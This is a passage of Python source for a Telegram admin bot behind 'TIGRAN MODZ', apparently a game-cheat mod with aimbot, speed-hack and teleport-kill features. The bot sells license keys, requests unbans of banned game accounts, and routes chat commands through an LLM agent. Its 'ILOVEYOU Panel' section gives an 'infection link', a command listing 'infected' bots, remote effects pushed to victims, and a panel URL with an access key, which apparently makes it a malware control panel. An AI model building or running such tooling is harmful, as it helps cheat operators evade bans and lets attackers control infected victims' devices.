                "line_items[0][quantity]": 1,
            }, timeout=15)
        if r.status_code == 200:
            return r.json().get('url')
    except: pass
    return None


def tg_achievements_checker():
    while True:
        try:
            for cid, data in ADMIN_ACTIVITY.items():
                if data['actions'] >= 10:
                    tg_add_achievement(cid, "🔥 Active admin (10+)")
                if data['actions'] >= 50:
                    tg_add_achievement(cid, "🚀 Pro (50+)")
            if len(generated_keys) >= 100:
                for cid in ADMIN_ACTIVITY.keys():
                    tg_add_achievement(cid, "💎 100+ keys")
        except Exception as e:
            print(f"[TG] achievements error: {e}")
        time.sleep(3600)
        
# ==================== OWNER AI-АГЕНТ ====================
def tg_owner_ai_agent(chat_id, text):
    if not OPENAI_API_KEY:
        return None
    system_prompt = (
        "Ты — умный агент управления Telegram-ботом TIGRAN MODZ.\n"
        "Ты должен понять что хочет пользователь и вернуть ТОЛЬКО JSON.\n\n"
        "ЕСЛИ ЭТО КОМАНДА УПРАВЛЕНИЯ — верни:\n"
        '{"action": "ТИП", "params": {...}}\n\n'
        "Доступные action:\n"
        "- create_key: {\"custom_key\":\"...\", \"prefix\":\"TIGRAN-MDZ-PROXY\", \"limit\":1, \"days\":7}\n"
        "- revoke_key: {\"key\":\"...\"}\n"
        "- list_keys: {}\n"
        "- list_sessions: {}\n"
        "- list_admins: {}\n"
        "- add_admin: {\"id\":\"123456789\", \"role\":\"admin|superadmin\"}\n"
        "- del_admin: {\"id\":\"123456789\"}\n"
        "- set_role: {\"id\":\"123456789\", \"role\":\"admin|superadmin\"}\n"
        "- set_language: {\"lang\":\"ru|en|vi|hy|...\"}\n"
        "- server_off: {\"message\":\"Update in progress\"}\n"
        "- server_on: {}\n"
        "- stats: {}\n"
        "- backup: {}\n"        "- set_battery: {\"level\":\"40\"}\n"
        "- reset_battery: {}\n"
        "- unban_account: {\"token\":\"hex-token или MASTER\", \"note\":\"необязательно\"}\n"
        "- unban_history: {}\n\n"
        "ЕСЛИ ЭТО ВОПРОС / РАЗГОВОР / ПЕРЕВОД — верни:\n"
        '{"action": "chat", "params": {"question": "текст вопроса"}}\n\n'
        "======================================================\n"
        "ВАЖНО! У ТЕБЯ ЕСТЬ ПОЛНЫЙ ДОСТУП К ТЕКСТАМ МОДА (UI).\n"
        "Если пользователь просит поменять какой-либо текст (кнопку, вкладку, заголовок), "
        "найди подходящий ключ из списка ниже и верни action 'set_text'.\n\n"
        "СПИСОК ВСЕХ ДОСТУПНЫХ КЛЮЧЕЙ:\n"
        "Авторизация: join_telegram_text, telegram_url, auth_title, auth_subtitle, update_title, update_message\n"
        "Главное меню: menu_title, tab_combat, tab_visuals, tab_memory, tab_settings\n"
        "Вкладка Combat: aim_enable, aim_silent, aim_body, aim_legit, aim_rage, aim_kill, aim_fov, aim_dist, aim_magnet_dist, aim_bot, aim_ignore_bot, aim_ignore_knock, aim_no_recoil, aim_priority, aim_smooth, aim_range, aim_hs_rate\n"
        "Вкладка Visuals: vis_enable, vis_line, vis_box, vis_box_fill, vis_health, vis_moco, vis_weapon, vis_aimline, vis_namedist, vis_info, vis_settings_header, vis_line_color, vis_box_color, vis_box_fill_color, vis_namedist_color, vis_aimline_color, vis_moco_color\n"
        "Вкладка Memory: mem_bypass, mem_speed, mem_ghost, mem_tele_revive, mem_auto_revive, mem_tpwall, mem_masskill, mem_underkill, mem_aimmag_v1, mem_aimmag_v2, mem_fpsboost, mem_floatmenu, mem_fly_enable, mem_fly_height, mem_fly_speed, mem_hitfly, mem_hitfly_height, mem_hitfly_speed, mem_tpplayer, mem_telekill_v1, mem_telekill_v2, mem_fly_air\n\n"
        "ПРИМЕРЫ КОМАНД (СМЕЛО ИСПОЛЬЗУЙ ЭТУ ЛОГИКУ):\n"
        "'Поменяй Aim на AimBot' → {\"action\":\"set_text\",\"params\":{\"key\":\"aim_enable\",\"value\":\"AimBot\"}}\n"
        "'Поменяй Aimbot на Снайпер' → {\"action\":\"set_text\",\"params\":{\"key\":\"aim_bot\",\"value\":\"Снайпер\"}}\n"
        "'Поменяй TIGRAN TEAM на TIGRAN MODS ROOT' → {\"action\":\"set_text\",\"params\":{\"key\":\"menu_title\",\"value\":\"TIGRAN MODS ROOT\"}}\n"
        "'Смени вкладку Combat на Оружие' → {\"action\":\"set_text\",\"params\":{\"key\":\"tab_combat\",\"value\":\"Оружие\"}}\n"
        "'Поменяй Speed Hack на Турбо' → {\"action\":\"set_text\",\"params\":{\"key\":\"mem_speed\",\"value\":\"Турбо\"}}\n"
        "'Поменяй название кнопки телеграма на JOIN TG' → {\"action\":\"set_text\",\"params\":{\"key\":\"join_telegram_text\",\"value\":\"JOIN TG\"}}\n"
        "'Создай ключ на 30 дней' → {\"action\":\"create_key\",\"params\":{\"limit\":1,\"days\":30}}\n"
        "'Выключи сервер на техработы' → {\"action\":\"server_off\",\"params\":{\"message\":\"Техработы, зайдите позже\"}}\n"
        "'Разбань аккаунт d5a89b7c8deb5413cc7d3abec084b113' → {\"action\":\"unban_account\",\"params\":{\"token\":\"d5a89b7c8deb5413cc7d3abec084b113\"}}\n"
        "======================================================\n"
        "ВАЖНО: если сомневаешься — выбирай 'chat'.\n"
        "Верни ТОЛЬКО JSON.\n"
    )
    try:
        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={
                "model": OPENAI_MODEL,
                "messages": [
                    {"role": "system", "content": system_prompt},
                    {"role": "user", "content": text[:1500]}
                ]
            }, timeout=25)
        if r.status_code != 200:
            return None
        content = r.json()['choices'][0]['message']['content'].strip()
        content = re.sub(r'^```(?:json)?\s*|\s*```$', '', content, flags=re.MULTILINE).strip()
        m = re.search(r'\{[\s\S]*\}', content)
        if m:
            content = m.group(0)
        return json.loads(content)
    except Exception as e:
        print(f"[OwnerAI] error: {e}")
        return None


def tg_owner_execute_ai(chat_id, action_data):
    act = action_data.get('action', 'chat')
    params = action_data.get('params') or {}
    if act == 'chat':
        return False
    
    if act == 'create_key':
        custom = params.get('custom_key')
        if custom:
            new_key = normalize_key(custom)
            if new_key in generated_keys:
                tg_send(chat_id, f"⚠️ Key exists: <code>{new_key}</code>")
                return True
        else:
            new_key = generate_key(params.get('prefix', 'TIGRAN-MDZ-PROXY'))
        try: limit = max(1, int(params.get('limit', 1)))
        except: limit = 1
        try: days = max(1, int(params.get('days', 7)))
        except: days = 7
        generated_keys[new_key] = {
            'prefix': new_key.rsplit('-', 1)[0] if '-' in new_key else 'TIGRAN-MDZ-PROXY',
            'limit': limit, 'days': days,
            'created': datetime.now().isoformat(), 'used_ips': []
        }
        save_data()
        tg_log("ai_genkey", chat_id, new_key)
        tg_send(chat_id, f"🤖 <b>AI created key</b>\n\n<code>{new_key}</code>\n\nLimit: {limit} IP\nDays: {days}")
        return True
        
    if act == 'revoke_key':
        key = normalize_key(params.get('key', ''))
        if key in generated_keys:
            for ip in generated_keys[key]['used_ips']:
                registered_ips.pop(ip, None); key_expiry.pop(ip, None)
            del generated_keys[key]; save_data()
            tg_log("ai_revoke", chat_id, key)
            tg_send(chat_id, f"🤖 <b>AI deleted:</b>\n<code>{key}</code>")
        else:
            tg_send(chat_id, f"🤖 Key <code>{key}</code> not found.")
        return True
        
    if act == 'list_keys':
        if not generated_keys:
            tg_send(chat_id, "🤖 No keys.")
            return True
        lines = ["🤖 <b>Keys:</b>\n"]
        for k, v in list(generated_keys.items())[:30]:
            lines.append(f"<code>{k}</code> — {len(v['used_ips'])}/{v['limit']} · {v['days']}d")
        tg_send(chat_id, "\n".join(lines))
        return True
        
    if act == 'list_sessions':
        if not registered_ips:
            tg_send(chat_id, "🤖 No sessions.")
            return True
        lines = ["🤖 <b>Sessions:</b>\n"]
        for ip, key in list(registered_ips.items())[:30]:
            exp = key_expiry.get(ip)
            exp_str = exp.strftime('%d/%m/%Y') if exp else '-'
            lines.append(f"<code>{ip}</code> — {key} · {exp_str}")
        tg_send(chat_id, "\n".join(lines))
        return True
        
    if act == 'list_admins':
        data = load_admins_data()
        admins = data.get('admins', [])
        lines = [f"🤖 👑 <b>Owner:</b> <code>{TELEGRAM_ADMIN_ID}</code>\n"]
        if admins:
            lines.append(f"⭐🎖 <b>Admins ({len(admins)}):</b>")
            for a in admins:
                em = role_emoji(a.get('role', 'admin'))
                lines.append(f"{em} <code>{a.get('id')}</code> [{a.get('role','admin')}]")
        tg_send(chat_id, "\n".join(lines))
        return True
        
    if act == 'add_admin':
        new_id = str(params.get('id', '')).strip()
        new_role = (params.get('role') or 'admin').lower()
        if not new_id.isdigit():
            tg_send(chat_id, "🤖 ID must be numeric.")
            return True
        if new_role not in ('admin', 'superadmin'):
            new_role = 'admin'
        if new_id == str(TELEGRAM_ADMIN_ID):
            tg_send(chat_id, "🤖 Already owner.")
            return True
        data = load_admins_data()
        if any(str(a.get('id')) == new_id for a in data['admins']):
            tg_send(chat_id, f"🤖 <code>{new_id}</code> already admin.")
            return True
        data['admins'].append({
            "id": new_id, "name": "", "role": new_role,
            "permissions": {"manage_keys": True, "broadcast": False,
                            "change_ui": False, "manage_admins": False, "server_control": False},
            "added_by": str(chat_id), "added_at": datetime.now().isoformat()
        })
        save_admins_data(data)
        tg_log("ai_addadmin", chat_id, f"{new_id}:{new_role}")
        em = role_emoji(new_role)
        tg_send(chat_id, f"🤖 ✅ {em} Added <code>{new_id}</code> [{new_role}]")
        try: tg_send(new_id, f"{em} You are now ({new_role})!\nWrite /help")
        except: pass
        return True
        
    if act == 'del_admin':
        del_id = str(params.get('id', '')).strip()
        data = load_admins_data()
        if not any(str(a.get('id')) == del_id for a in data['admins']):
            tg_send(chat_id, f"🤖 <code>{del_id}</code> not found.")
            return True
        data['admins'] = [a for a in data['admins'] if str(a.get('id')) != del_id]
        save_admins_data(data)
        tg_log("ai_deladmin", chat_id, del_id)
        tg_send(chat_id, f"🤖 🗑 Removed <code>{del_id}</code>")
        return True
        
    if act == 'set_role':
        tgt_id = str(params.get('id', '')).strip()
        new_role = (params.get('role') or '').lower()
        if new_role not in ('admin', 'superadmin'):
            tg_send(chat_id, "🤖 Role: admin or superadmin.")
            return True
        data = load_admins_data()
        found = False
        for a in data['admins']:
            if str(a.get('id')) == tgt_id:
                a['role'] = new_role; found = True; break
        if not found:
            tg_send(chat_id, f"🤖 <code>{tgt_id}</code> not found.")
            return True
        save_admins_data(data)
        tg_send(chat_id, f"🤖 ✅ <code>{tgt_id}</code> → {role_emoji(new_role)} {new_role}")
        return True
        
    if act == 'set_language':
        new_lang_code = (params.get('lang') or '').lower().strip()
        if new_lang_code in LANG_ALIASES:
            new_lang_code = LANG_ALIASES[new_lang_code]
        ok, msg = set_lang(new_lang_code)
        if ok:
            tg_send(chat_id, f"🌐 <b>{t('lang.changed')}:</b> {msg}\n\n{t('menu.choose')}")
            tg_main_menu(chat_id)
        else:
            tg_send(chat_id, f"❌ {msg}")
        return True
        
    if act == 'stats':
        tg_send(chat_id,
            f"🤖 <b>{t('stats.title')}</b>\n\n"
            f"{t('stats.keys')}: {len(generated_keys)}\n"
            f"{t('stats.ips')}: {len(registered_ips)}\n"
            f"{t('stats.ai')}: {sum(len(v) for v in _ai_requests.values())}\n"
            f"{t('stats.admins')}: {1 + len(load_admins_data().get('admins', []))}")
        return True
        
    if act == 'backup':
        try:
            payload = {
                "generated_keys": generated_keys, "registered_ips": registered_ips,
                "key_expiry": {k: v.isoformat() for k, v in key_expiry.items()},
                "admins": load_admins_data(),
                "exported_at": datetime.now().isoformat()
            }
            text_b = json.dumps(payload, ensure_ascii=False, indent=2)
            if len(text_b) < 3500:
                tg_send(chat_id, f"🤖 <b>Backup</b>\n\n<pre>{text_b}</pre>")
            else:
                for i in range(0, len(text_b), 3500):
                    tg_send(chat_id, f"<pre>{text_b[i:i+3500]}</pre>")
        except Exception as e:
            tg_send(chat_id, f"🤖 Error: {e}")
        return True

    if act == 'set_battery':
        level = params.get('level', '100')
        tg_send(chat_id, f"🤖 Устанавливаю батарею на <b>{level}%</b>...")
        success, msg = spoof_battery(level)
        tg_send(chat_id, msg)
        return True

    if act == 'reset_battery':
        tg_send(chat_id, "🤖 Сбрасываю батарею к реальным значениям...")
        success, msg = reset_battery()
        tg_send(chat_id, msg)
        return True

    if act == 'unban_account':
        token = str(params.get('token', '')).strip()
        note  = str(params.get('note', ''))[:200]
        if not token:
            tg_send(chat_id,
                "🤖 <b>AI:</b> нужен токен аккаунта.\n\n"
                "Формат: <code>разбань аккаунт TOKEN</code>\n"
                "Или: <code>сними бан TIGRAN</code> для тигран-токена")
            return True
        tg_send(chat_id, "🤖 <i>Отправляю запрос на сервис разбана...</i>")
        result = unban_account_remote(token)
        entry = unban_log(chat_id, token, note, result)
        if result.get('ok'):
            tg_send(chat_id,
                f"🤖 ✅ <b>Разбан отправлен</b>\n\n"
                f"Token: <code>{entry['token_preview']}</code>\n"
                f"Status: <b>{result.get('status')}</b>\n"
                f"Note: {note or '—'}\n\n"
                f"<b>Ответ сервиса:</b>\n"
                f"<pre>{json.dumps(result.get('data', {}), ensure_ascii=False, indent=2)[:900]}</pre>")
            tg_notify_all_admins(
                f"🔓 <b>AI UNBAN</b> от <code>{chat_id}</code>\n"
                f"Token: <code>{entry['token_preview']}</code>\n"
                f"Status: {result.get('status')}"
            )
        else:
            tg_send(chat_id,
                f"🤖 ❌ <b>Ошибка разбана</b>\n\n"
                f"Error: <code>{result.get('error','UNKNOWN')}</code>\n"
                f"Status: <code>{result.get('status','?')}</code>")
        return True

    if act == 'unban_history':
        if not UNBAN_HISTORY:
            tg_send(chat_id, "🤖 📭 Нет истории разбанов.")
            return True
        lines = [f"🤖 🔓 <b>Последние {min(15, len(UNBAN_HISTORY))} разбанов:</b>\n"]
        for h in UNBAN_HISTORY[-15:]:
            mark = "✅" if h.get('ok') else "❌"
            when = h.get('at', '')[:16].replace('T', ' ')
            lines.append(
                f"{mark} <code>{h.get('token_preview','?')}</code>\n"
                f"   {when} · by <code>{h.get('by','?')}</code>"
            )
        tg_send(chat_id, "\n".join(lines))
        return True

    if act == 'set_text':
        ui_key = params.get('key')
        ui_val = params.get('value')
        if not ui_key or ui_val is None:
            tg_send(chat_id, "🤖 ❌ Нужны key и value.")
            return True
        cfg = load_ui_config()
        if ui_key in cfg:
            cfg[ui_key] = str(ui_val)
            save_ui_config(cfg)
            tg_log("ai_set_text", chat_id, f"{ui_key}={ui_val}")
            tg_send(chat_id, f"🤖 ✅ UI <code>{ui_key}</code> → {ui_val}\n\n<i>Перезапустите игру, чтобы увидеть изменения.</i>")
        else:
            tg_send(chat_id, f"🤖 ❌ Key <code>{ui_key}</code> not found.\nAvailable: {', '.join(cfg.keys())}")
        return True

    if act == 'server_off':
        if not is_main_admin(chat_id):
            tg_send(chat_id, "🤖 ⛔ Только OWNER.")
            return True
        msg = params.get('message', 'Server is under maintenance. Please wait.')
        set_server_status(False, msg)
        tg_send(chat_id, f"🤖 🔴 <b>SERVER DISABLED via AI</b>\n\nMessage: {msg}")
        return True

    if act == 'server_on':
        if not is_main_admin(chat_id):
            tg_send(chat_id, "🤖 ⛔ Только OWNER.")
            return True
        set_server_status(True, "Server is Active")
        tg_send(chat_id, "🤖 🟢 <b>SERVER ENABLED via AI</b>")
        return True

    return False


# ==================== CALLBACK HANDLER ====================
def tg_handle_callback(callback):
    chat_id = callback["message"]["chat"]["id"]
    msg_id = callback["message"]["message_id"]
    data = callback.get("data", "")
    cb_id = callback["id"]
    role = get_user_role(chat_id)
    if role == "guest":
        tg_answer_callback(cb_id, t("access.denied"), alert=True)
        return
    tg_answer_callback(cb_id, "")
    try:
        if data == "love_menu":
            bot_text = (
                "💌 <b>ILOVEYOU Panel</b>\n\n"
                "<b>Команды (пиши текстом):</b>\n"
                "• <code>текст: I LOVE YOU</code> — смена текста\n"
                "• <code>подпись: Ты мой навсегда ❤</code> — подзаголовок\n"
                "• <code>включи rainbow</code> / <code>отключи rainbow</code>\n"
                "• <code>включи hearts</code> / <code>отключи hearts</code>\n"
                "• <code>включи matrix</code> / <code>отключи matrix</code>\n"
                "• <code>включи rain</code> / <code>отключи rain</code>\n"
                "• <code>включи glitch</code> / <code>отключи glitch</code>\n"
                "• <code>отключи все эффекты</code>\n"
                "• <code>боты</code> — список заражённых\n"
                "• <code>отключи сервер iloveyou</code> — удалить со всех\n\n"
                "<b>Ссылка для заражения:</b>\n"
                "<code>https://yourtigranmodsankit.org/offdrrvirusofficialtigranmods</code>\n\n"
                "<b>Панель:</b>\n"
                "<code>https://yourtigranmodsankit.org/cffggglviloveyoutigranpanel?key=ILOVEYOU_TIGRAN_2026</code>"
            )
            tg_send(chat_id, bot_text)
            return
        # === ПЕРВЫМ ДЕЛОМ: обработка галочек прав ===
        if data.startswith("perm_"):
            parts = data.split("_", 2)
            if len(parts) != 3:
                tg_answer_callback(cb_id, "❌ Bad data", alert=True); return
            _, target_id, perm_name = parts
            if not has_permission(chat_id, 'manage_admins'):
                tg_answer_callback(cb_id, "⛔ No rights", alert=True); return
            adm_data = load_admins_data()
            found = False
            for a in adm_data['admins']:
                if str(a.get('id')) == target_id:
                    if 'permissions' not in a or not isinstance(a['permissions'], dict):
                        a['permissions'] = {
}
                    a['permissions'][perm_name] = not a['permissions'].get(perm_name, False)
                    found = True
                    break
            if not found:
                tg_answer_callback(cb_id, "❌ Admin not found", alert=True); return
            save_admins_data(adm_data)
            tg_log("perm_toggle", chat_id, f"{target_id}:{perm_name}")
            perms = next(a for a in adm_data['admins'] if str(a.get('id')) == target_id).get('permissions', {})
            buttons = [
                [{"text": ("✅ " if perms.get('manage_keys') else "❌ ") + "Keys", "callback_data": f"perm_{target_id}_manage_keys"}],
                [{"text": ("✅ " if perms.get('broadcast') else "❌ ") + "Broadcast", "callback_data": f"perm_{target_id}_broadcast"}],
                [{"text": ("✅ " if perms.get('change_ui') else "❌ ") + "UI Text", "callback_data": f"perm_{target_id}_change_ui"}],
                [{"text": ("✅ " if perms.get('manage_admins') else "❌ ") + "Admins", "callback_data": f"perm_{target_id}_manage_admins"}],
                [{"text": ("✅ " if perms.get('server_control') else "❌ ") + "Server", "callback_data": f"perm_{target_id}_server_control"}],
                [{"text": ("✅ " if perms.get('love_menu') else "❌ ") + "💌 Love: Menu", "callback_data": f"perm_{target_id}_love_menu"}],
                [{"text": ("✅ " if perms.get('love_links') else "❌ ") + "🔗 Love: Links", "callback_data": f"perm_{target_id}_love_links"}],
                [{"text": ("✅ " if perms.get('love_text') else "❌ ") + "✏️ Love: Text", "callback_data": f"perm_{target_id}_love_text"}],
                [{"text": ("✅ " if perms.get('love_effects') else "❌ ") + "🎨 Love: Effects", "callback_data": f"perm_{target_id}_love_effects"}],
                [{"text": ("✅ " if perms.get('love_panel') else "❌ ") + "🖥 Love: Panel", "callback_data": f"perm_{target_id}_love_panel"}],
                [{"text": ("✅ " if perms.get('love_bots') else "❌ ") + "🔍 Love: Bots", "callback_data": f"perm_{target_id}_love_bots"}],
                [{"text": ("✅ " if perms.get('love_uninstall') else "❌ ") + "🗑 Love: Uninstall", "callback_data": f"perm_{target_id}_love_uninstall"}],
                [{"text": "◀ Back", "callback_data": "menu_back"}]
            ]
            tg_edit_message(chat_id, msg_id, f"⚙ <b>Permissions for</b> <code>{target_id}</code>:\nClick to toggle.", buttons)
            return

        if data.startswith("setlang_"):
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True)
                return
            code = data.replace("setlang_", "")
            ok, msg = set_lang(code)
            if ok:
                tg_edit_message(chat_id, msg_id,
                    f"🌐 <b>{t('lang.changed')}:</b> {msg}",
                    [[{"text": t("btn.back"), "callback_data": "menu_back"}]])
                tg_main_menu(chat_id)
            else:
                tg_edit_message(chat_id, msg_id, f"❌ {msg}",
                    [[{"text": t("btn.back"), "callback_data": "menu_back"}]])
            return

        if data == "menu_back":
            tg_main_menu(chat_id); return
        if data == "noop":
            return
        if data.startswith("menu_keys_"):
            try: page = int(data.split("_")[-1])
            except: page = 0
            tg_menu_keys(chat_id, msg_id, page); return
        if data == "menu_sessions":
            tg_menu_sessions(chat_id, msg_id); return
        if data == "menu_stats":
            tg_menu_stats(chat_id, msg_id); return
        if data == "menu_admins":
            tg_menu_admins(chat_id, msg_id); return
        if data == "menu_quick":
            tg_menu_quick(chat_id, msg_id); return
        if data == "menu_utils":
            tg_menu_utils(chat_id, msg_id); return
        if data == "menu_reports":
            tg_menu_reports(chat_id, msg_id); return
        if data == "menu_fun":
            tg_menu_fun(chat_id, msg_id); return
        if data == "menu_security":
            tg_menu_security(chat_id, msg_id); return
        if data == "menu_tasks":
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True); return
            tg_menu_tasks(chat_id, msg_id); return
        if data == "menu_search":
            tg_edit_message(chat_id, msg_id,
                "🔍 <b>Search key</b>\n\n<code>/find PART_OF_KEY</code>",
                [[{"text": t("btn.back"), "callback_data": "menu_back"}]])
            return
        if data == "quick_genkey":
            new_key = generate_key("TIGRAN-MDZ-PROXY")
            generated_keys[new_key] = {
                'prefix': 'TIGRAN-MDZ-PROXY', 'limit': 1, 'days': 7,
                'created': datetime.now().isoformat(), 'used_ips': []
            }
            save_data()
            tg_log("genkey_btn", chat_id, new_key)
            tg_send(chat_id, f"✅ <b>{t('keys.created')}</b>\n\n<code>{new_key}</code>\n\n1 IP · 7d")
            return
        if data == "quick_genkey_big":
            new_key = generate_key("TIGRAN-MDZ-PROXY")
            generated_keys[new_key] = {
                'prefix': 'TIGRAN-MDZ-PROXY', 'limit': 5, 'days': 30,
                'created': datetime.now().isoformat(), 'used_ips': []
            }
            save_data()
            tg_log("genkey_btn", chat_id, new_key)
            tg_send(chat_id, f"✅ <b>{t('keys.created')}</b>\n\n<code>{new_key}</code>\n\n5 IP · 30d")
            return
        if data == "quick_bulk10":
            if not is_super_or_owner(chat_id):
                tg_answer_callback(cb_id, "⛔ No rights", alert=True); return
            keys = tg_bulk_create_keys(chat_id, 10, "TIGRAN-MDZ-PROXY", 1, 7)
            lines = [f"✅ <b>10 keys created:</b>\n"]
            for k in keys:
                lines.append(f"<code>{k}</code>")
            tg_send(chat_id, "\n".join(lines))
            return
        if data == "menu_addadmin":
            if not is_super_or_owner(chat_id):
                tg_answer_callback(cb_id, "⛔ No rights", alert=True); return
            tg_send(chat_id, "<code>/addadmin 123456789 admin</code>\n<code>/editadmin 123456789</code>")
            return
        if data == "menu_backup":
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True); return
            payload = {
                "generated_keys": generated_keys, "registered_ips": registered_ips,
                "key_expiry": {k: v.isoformat() for k, v in key_expiry.items()},
                "admins": load_admins_data(), "exported_at": datetime.now().isoformat()
            }
            text_b = json.dumps(payload, ensure_ascii=False, indent=2)
            if len(text_b) < 3500:
                tg_send(chat_id, f"💾 <b>Backup</b>\n\n<pre>{text_b}</pre>")
            else:
                for i in range(0, len(text_b), 3500):
                    tg_send(chat_id, f"<pre>{text_b[i:i+3500]}</pre>")
            return
        if data == "menu_logs":
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True); return
            adata = load_admins_data()
            logs = adata.get('logs', [])[-15:]
            if not logs:
                tg_edit_message(chat_id, msg_id, "No logs yet.",
                    [[{"text": t("btn.back"), "callback_data": "menu_back"}]])
                return
            lines = ["📜 <b>Recent:</b>\n"]
            for l in logs:
                t_time = l.get('at', '')[:16].replace('T', ' ')
                lines.append(f"<code>{t_time}</code> · {l.get('by')} · <b>{l.get('action')}</b> {l.get('target','')}")
            tg_edit_message(chat_id, msg_id, "\n".join(lines),
                [[{"text": t("btn.back"), "callback_data": "menu_back"}]])
            return
        if data == "menu_broadcast":
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True); return
            tg_send(chat_id, "📢 <code>/broadcast Text</code>")
            return
        if data == "menu_setpass":
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True); return
            tg_send(chat_id, "🔑 <code>/setpass NewPassword</code>")
            return
        if data == "menu_settings":
            if not is_main_admin(chat_id):
                tg_answer_callback(cb_id, "⛔ Only owner", alert=True); return
            settings_text = (
                f"⚙ <b>Settings</b>\n\n"
                f"🔒 Secure cookies: ON\n"
                f"🛡 Security headers: ON\n"
                f"⏱ AI rate-limit: <b>{AI_RATE_LIMIT}/h</b>\n"
                f"🔐 Max login attempts: <b>{MAX_LOGIN_ATTEMPTS}</b>\n"
                f"🌍 Trust proxy: <b>{'Yes' if TRUST_PROXY else 'No'}</b>\n"
                f"🌐 <b>{t('lang.current')}:</b> {LANG_NAMES.get(_current_lang, _current_lang)}"
            )
            tg_edit_message(chat_id, msg_id, settings_text,
                [[{"text": t("btn.back"), "callback_data": "menu_back"}]])
            return
        tg_answer_callback(cb_id, "⚠ Unknown", alert=False)
    except Exception as e:
        print(f"[TG] callback error: {e}")
        tg_send(chat_id, f"❌ Error: {e}")


# ==================== КОМАНДЫ БОТА ====================
def tg_handle_command(chat_id, text):
    role = get_user_role(chat_id)
    if role == "guest":
        tg_send(chat_id,
            f"{t('access.denied')}\n\n"
            f"{t('access.your_id')}: <code>{chat_id}</code>\n\n"
            f"{t('access.ask_admin')}"
        )
        return

    tg_admin_register_activity(chat_id, "command")

    parts = text.strip().split(maxsplit=1)
    cmd = parts[0].lower() if parts else ""
    args = parts[1].split() if len(parts) > 1 else []
    rest = parts[1] if len(parts) > 1 else ""

    if cmd == "/mode":
        if not args:
            tg_send(chat_id, "Использование: /mode openai | deepseek")
        else:
            mode = args[0].strip().lower()
            if mode in ("openai", "deepseek"):
                _ai_mode_memory[str(chat_id)] = mode
                tg_send(chat_id, f"✅ Режим AI переключён на: {mode}")
            else:
                tg_send(chat_id, "❌ Доступно: openai, deepseek")
        return

    if cmd in ("/start", "/help"):
        is_owner = role == "owner"
        is_super = role in ("owner", "superadmin")
        help_text = (
            f"{role_emoji(role)} <b>{t('menu.title')}</b>\n"
            f"{t('menu.role')}: <b>{t('role.' + role).upper()}</b> · ID: <code>{chat_id}</code>\n\n"
            "🔑 <b>Keys:</b>\n"
            "/genkey [prefix] [limit] [days]\n"
            "/keys · /revoke KEY · /extend KEY 30 · /qr KEY\n"
            "/bulk 10 PREFIX 1 7 · /export csv|json\n"
            "/sessions · /stats · /find PART\n\n"
            "🎨 <b>UI & Мод:</b>\n"
            "/set_text KEY VALUE — поменять текст в моде\n"
            "/show_ui — посмотреть все тексты\n"
            "/lang · /server_off · /server_on\n\n"
            "🛠 <b>Utils:</b>\n"
            "/short · /hash · /b64enc · /b64dec\n"
            "/pass 20 · /weather · /currency\n\n"
            "🎮 <b>Fun:</b>\n"
            "/bonus · /rep · /quiz · /guess · /events\n\n"
        )
        if is_super:
            help_text += (
                "\n🎖 <b>Admins:</b>\n"
                "/admins · /addadmin ID role · /deladmin ID\n"
                "/editadmin ID · /setrole ID role · /dm ID Text · /poll Q|A|B\n"
            )
        if is_owner:
            help_text += (
                "\n👑 <b>Owner only:</b>\n"
                "/setpass PASS · /broadcast TEXT\n"
                "/backup · /logs · /report · /heatmap · /activity\n"
                "/ban IP · /unban IP\n"
                "/schedule broadcast 3600 TEXT · /tasks\n"
                "/sheets · /email · /github · /stripe\n"
                "/unban_account TOKEN · /unban_history\n"
            )
        help_text += "\n🤖 <b>AI:</b> пиши без / — ИИ поймет и сделает (например: 'Поменяй Aim на AimBot')"
        tg_send(chat_id, help_text)
        tg_main_menu(chat_id)
        return
        
    if cmd == "/lang":
        if not is_main_admin(chat_id):
            tg_send(chat_id, "⛔ Only OWNER."); return
        buttons = []
        row = []
        for code, name in LANG_NAMES.items():
            row.append({"text": name, "callback_data": f"setlang_{code}"})
            if len(row) == 3:
                buttons.append(row); row = []
        if row: buttons.append(row)
        tg_send_buttons(chat_id,
            f"🌐 <b>{t('lang.current')}:</b> {LANG_NAMES.get(_current_lang, _current_lang)}\n\n"
            f"Choose language:",
            buttons)
        return

    if cmd == "/genkey":
        prefix = args[0] if len(args) > 0 else "TIGRAN-MDZ-PROXY"
        try: limit = max(1, int(args[1])) if len(args) > 1 else 1
        except: limit = 1
        try: days = max(1, int(args[2])) if len(args) > 2 else 7
        except: days = 7
        new_key = generate_key(prefix)
        generated_keys[new_key] = {
            'prefix': normalize_key(prefix) or "TIGRAN-MDZ-PROXY",
            'limit': limit, 'days': days,
            'created': datetime.now().isoformat(), 'used_ips': []
        }
        save_data()
        tg_log("genkey", chat_id, new_key)
        tg_send(chat_id, f"✅ <b>{t('keys.created')}</b>\n\n<code>{new_key}</code>\n\nLimit IP: {limit}\nDays: {days}")
        return

    if cmd == "/keys":
        if not generated_keys:
            tg_send(chat_id, t("keys.none")); return
        lines = [f"📋 <b>{t('keys.title')}:</b>\n"]
        for k, v in list(generated_keys.items())[:30]:
            lines.append(f"<code>{k}</code> — {len(v['used_ips'])}/{v['limit']} · {v['days']}d")
        tg_send(chat_id, "\n".join(lines))
        return

    if cmd == "/revoke":
        if not args: tg_send(chat_id, "/revoke KEY"); return
        key = normalize_key(args[0])
        if key in generated_keys:
            for ip in generated_keys[key]['used_ips']:
                registered_ips.pop(ip, None); key_expiry.pop(ip, None)
            del generated_keys[key]; save_data()
            tg_log("revoke", chat_id, key)
            tg_send(chat_id, f"🗑 Revoked: <code>{key}</code>")
        else:
            tg_send(chat_id, f"❌ {t('keys.not_found')}")
        return

    if cmd == "/bulk":
        if not is_super_or_owner(chat_id):
            tg_send(chat_id, "⛔ No rights."); return
        if len(args) < 1:
            tg_send(chat_id, "<code>/bulk 10 PREFIX 1 7</code>")
            return
        cnt = args[0]
        pf = args[1] if len(args) > 1 else "TIGRAN-MDZ-PROXY"
        lim = args[2] if len(args) > 2 else 1
